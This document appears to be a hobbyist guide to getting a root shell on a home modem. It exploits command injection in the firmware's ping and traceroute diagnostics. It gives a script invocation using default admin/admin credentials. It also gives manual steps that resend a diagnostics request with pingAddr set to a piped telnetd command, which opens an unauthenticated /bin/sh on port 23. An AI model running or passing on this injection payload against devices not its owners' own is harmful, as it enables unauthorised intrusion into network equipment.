# Gaining access to the shell

Each version of this modem has problems with how it handles arguments for "ping" and "traceroute" commands: Parameter injection is inevitable, due to plain concatenation of strings: `system(str)

Newer firmware versions have patched it by adding "client-side validation with basic Javascript", which essentially means **nothing**.

So you have two options:

1. Manual (the scenery is beautiful, a wonderful journey!)
1. Automatic (just invoke the shell and we're done)

## Automatic

1. Just use the script this way:

```
IP=192.168.N.N ADMIN_USER=admin ADMIN_PASS=admin bash start_telnet.sh
```

2. Don't close the terminal. This script will keep `telnetd` running: The HTTP request lifecycle is tied to `telnetd` as its child process on the modem side.
3. Use `telnet 192.168.N.N 23` to connect to the shell.

## Manual

1. Login.
2. Go to "Settings > Diagnostics"
3. Right click, then select "Inspect Element" or "Inspect".
4. Go to network tab.
5. Now enter "127.0.0.1" in the diagnostics form as address.
6. Press "Start".
7. Now check the "Network" tab in inspector again.
8. Find the request where it has `submit_button: ping_test` and `submit_type: do_ping`.
9. Right click on it, then select Edit and Resend.
10. Modify `pingAddr` to `|telnetd -p 23 -l /bin/sh`.
11. Send it.
12. Now you have a running `telnetd` on port 23 of the modem, which you can use with `telnet 192.168.N.N 23`
13. Close the browser tab and the modem's `telnetd` will be killed.